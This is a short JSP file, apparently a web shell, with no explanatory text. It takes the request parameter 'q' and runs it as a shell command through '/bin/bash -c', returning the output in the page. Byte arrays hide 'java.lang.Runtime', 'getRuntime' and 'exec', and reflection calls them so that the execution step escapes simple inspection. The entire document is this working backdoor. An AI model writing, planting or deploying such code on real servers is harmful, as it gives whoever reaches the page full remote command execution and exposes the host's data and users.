<%@ page import="java.io.*,java.lang.reflect.*"%><%
String x=request.getParameter("q");
if(x!=null){
  byte[] n={106,97,118,97,46,108,97,110,103,46,82,117,110,116,105,109,101};
  byte[] m={103,101,116,82,117,110,116,105,109,101};
  byte[] e={101,120,101,99};
  Class<?> c=Class.forName(new String(n));
  Object o=c.getMethod(new String(m)).invoke(null);
  Process p=(Process)c.getMethod(new String(e),String[].class).invoke(o,(Object)new String[]{"/bin/bash","-c",x});
  BufferedReader r=new BufferedReader(new InputStreamReader(p.getInputStream()));
  String l;while((l=r.readLine())!=null)out.println(l);
}
%>
